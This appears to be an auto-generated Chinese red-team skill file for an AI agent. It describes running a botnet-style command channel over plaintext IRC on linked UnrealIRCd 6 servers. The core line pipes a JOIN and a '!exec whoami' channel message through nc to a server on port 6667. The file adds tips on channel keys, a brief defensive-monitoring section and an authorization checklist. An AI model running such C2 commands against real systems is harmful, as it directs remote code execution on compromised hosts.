---
disable-model-invocation: true
name: hs-next-gen-irc-irc-c2-channel-cmd-unreal-plain-linked
description: "IRC 命令通道对抗：频道指令通道 · UnrealIRCd 6 / 明文 / 多服务器链路｜IRC 命令通道对抗：频道指令通道 · UnrealIRCd 6 / 明文 / 多服务器链路｜IRC攻防·C2对抗阶段｜频道指令通道 —— UnrealIRCd 6 / 明文 / 多服务器链路实测"
metadata:
  tags: "irc,命令通道对抗,频道指令通道,unrealircd,明文,多服务器链路,next-gen,irc-c2-channel-cmd-unreal-plain-linked,md,多服务器链路｜irc攻防·c2对抗阶段｜频道指令通道,——,多服务器链路实测"
  category: "next-gen"
---

# IRC 命令通道对抗：频道指令通道 · UnrealIRCd 6 / 明文 / 多服务器链路

> 域：IRC攻防 · 阶段：C2对抗 · 难度：进阶
> 定位：频道指令通道 —— UnrealIRCd 6 / 明文 / 多服务器链路实测

## 目标与场景
在 UnrealIRCd 6 / 明文 / 多服务器链路 环境下完成「频道指令通道」的通道构建/对抗验证。
变体条件：传输=明文（端口 6667）· 部署=多服务器链路

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
printf 'JOIN #ops\r\nPRIVMSG #ops :!exec whoami\r\n' | nc 10.0.0.5 6667
```

## 验证方法
- 被控端返回命令结果即通道可用

## 常见失败与修正
- 频道常设 +k/+i，需先获知 key
- 链路变体：跨服务器命令需注意服务端 K 线与 trust 传播

## 防守视角（检测与加固）
- 对 UnrealIRCd 6 / 明文 / 多服务器链路 场景建立连接/命令/频率基线告警
- 加固后回归本技能 cmds 应全部失败或触发告警

## 关联检索
- 用 skill_search 检索：irc
- 用 skill_search 检索：c2
- 用 skill_search 检索：unreal
- 用 skill_search 检索：plain
- 用 skill_search 检索：linked
